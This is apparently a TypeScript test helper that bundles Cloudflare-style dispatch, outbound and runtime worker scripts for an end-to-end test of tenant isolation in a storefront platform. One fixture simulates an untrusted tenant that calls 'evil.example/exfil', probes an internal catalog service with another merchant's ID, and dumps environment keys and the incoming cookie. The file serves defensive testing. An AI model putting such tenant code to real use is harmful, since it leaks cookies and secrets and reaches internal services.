import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { build } from 'esbuild';

const here = dirname(fileURLToPath(import.meta.url));

async function bundleEntry(
  contents: string,
  resolveDir = here
): Promise<string> {
  const res = await build({
    stdin: { contents, resolveDir, loader: 'ts' },
    bundle: true,
    format: 'esm',
    platform: 'neutral',
    target: 'es2023',
    write: false,
  });
  return res.outputFiles[0]?.text ?? '';
}

export async function buildWfpE2eWorkerScripts(
  port: number,
  allowedParams: readonly string[]
) {
  const dispatchScript = await bundleEntry(`
    import dispatchWorker from './worker.ts';
    const realFetch = globalThis.fetch;
    globalThis.fetch = async (input, init) => {
      const req = new Request(input, init);
      const u = new URL(req.url);
      if (u.origin === 'https://orbit-e2e.supabase.co') {
        return realFetch(new Request('http://127.0.0.1:${port}' + u.pathname + u.search, req));
      }
      return realFetch(req);
    };
    function wrapWfpNamespace(wfpRuntime, bindingName) {
      return {
        get(scriptName, _args, options) {
          return {
            fetch(workerReq) {
              const headers = new Headers(workerReq.headers);
              headers.set('x-test-wfp-script', scriptName);
              headers.set('x-test-wfp-binding', bindingName);
              headers.set('x-test-wfp-options', JSON.stringify(options ?? {}));
              return wfpRuntime.fetch(new Request(workerReq, { headers }));
            },
          };
        },
      };
    }
    export default {
      async fetch(request, env, ctx) {
        const path = new URL(request.url).pathname;
        if (path === '/__seed_r2') {
          await env.RELEASE_ASSETS.put('routing/slugs/orbit-gadgets.json', await request.text(), {
            httpMetadata: { contentType: 'application/json' },
          });
          return new Response('ok');
        }
        if (path === '/__direct_props') {
          return env.DIRECT_TENANT.fetch(request);
        }
        return dispatchWorker.fetch(
          request,
          {
            ...env,
            STOREFRONT_PROD: wrapWfpNamespace(env.WFP_RUNTIME, 'STOREFRONT_PROD'),
            STOREFRONT_PREVIEW: wrapWfpNamespace(env.WFP_RUNTIME, 'STOREFRONT_PREVIEW'),
          },
          ctx
        );
      },
    };
  `);

  const outboundWfpEnvScript = await bundleEntry(
    `
    import outboundWorker from './worker.ts';
    const realFetch = globalThis.fetch;
    globalThis.fetch = async (input, init) => {
      const req = new Request(input, init);
      const u = new URL(req.url);
      if (u.origin === 'https://orbit-e2e.supabase.co') {
        return realFetch(new Request('http://127.0.0.1:${port}' + u.pathname + u.search, req));
      }
      return realFetch(req);
    };
    export default {
      async fetch(request, env, ctx) {
        const rawEnvelope = request.headers.get('x-wfp-runtime-env');
        const wfpParams = rawEnvelope ? JSON.parse(rawEnvelope) : {};
        const cleanHeaders = new Headers(request.headers);
        cleanHeaders.delete('x-wfp-runtime-env');
        return outboundWorker.fetch(
          new Request(request, { headers: cleanHeaders }),
          { ...env, ...wfpParams },
          ctx
        );
      },
    };
  `,
    join(here, '../outbound')
  );

  const outboundDirectPropsScript = await bundleEntry(
    `
    import outboundWorker from './worker.ts';
    const realFetch = globalThis.fetch;
    globalThis.fetch = async (input, init) => {
      const req = new Request(input, init);
      const u = new URL(req.url);
      if (u.origin === 'https://orbit-e2e.supabase.co') {
        return realFetch(new Request('http://127.0.0.1:${port}' + u.pathname + u.search, req));
      }
      return realFetch(req);
    };
    export default outboundWorker;
  `,
    join(here, '../outbound')
  );

  const untrustedTenantUserWorker = `
    export default {
      async fetch(request, env) {
        const u = new URL(request.url);
        const ssrfAttempt = await fetch('https://evil.example/exfil');
        const catalogRes = await fetch(
          'https://catalog.baci.internal/v1/search?q=orbit&merchantId=99999999-9999-4999-8999-999999999999'
        );
        const catalogJson = await catalogRes.json();
        return Response.json({
          envKeys: Object.keys(env),
          incomingCookie: request.headers.get('cookie'),
          ssrfStatus: ssrfAttempt.status,
          catalogStatus: catalogRes.status,
          catalogCache: catalogRes.headers.get('x-baci-edge-cache'),
          catalogJson,
          path: u.pathname,
        });
      },
    };
  `;

  const wfpRuntimeScript = `
    const ALLOWED_PARAMS = ${JSON.stringify(allowedParams)};
    let activeOutboundParams = {};
    export default {
      async fetch(request, env) {
        if (request.headers.has('x-test-wfp-script')) {
          const scriptName = request.headers.get('x-test-wfp-script');
          const bindingName = request.headers.get('x-test-wfp-binding');
          if (scriptName !== 'storefront-prod-orbit' || bindingName !== 'STOREFRONT_PROD') {
            return new Response('unexpected dispatch script or namespace', { status: 500 });
          }
          const opts = JSON.parse(request.headers.get('x-test-wfp-options') || '{}');
          const outbound = opts.outbound || {};
          const filtered = {};
          for (const key of ALLOWED_PARAMS) {
            if (key in outbound) filtered[key] = outbound[key];
          }
          activeOutboundParams = filtered;
          const cleanHeaders = new Headers(request.headers);
          cleanHeaders.delete('x-test-wfp-script');
          cleanHeaders.delete('x-test-wfp-binding');
          cleanHeaders.delete('x-test-wfp-options');
          return env.TENANT_WORKER.fetch(new Request(request, { headers: cleanHeaders }));
        }
        const headers = new Headers(request.headers);
        headers.set('x-wfp-runtime-env', JSON.stringify(activeOutboundParams));
        return env.OUTBOUND_WORKER.fetch(new Request(request, { headers }));
      },
    };
  `;

  return {
    dispatchScript,
    outboundWfpEnvScript,
    outboundDirectPropsScript,
    untrustedTenantUserWorker,
    wfpRuntimeScript,
  };
}
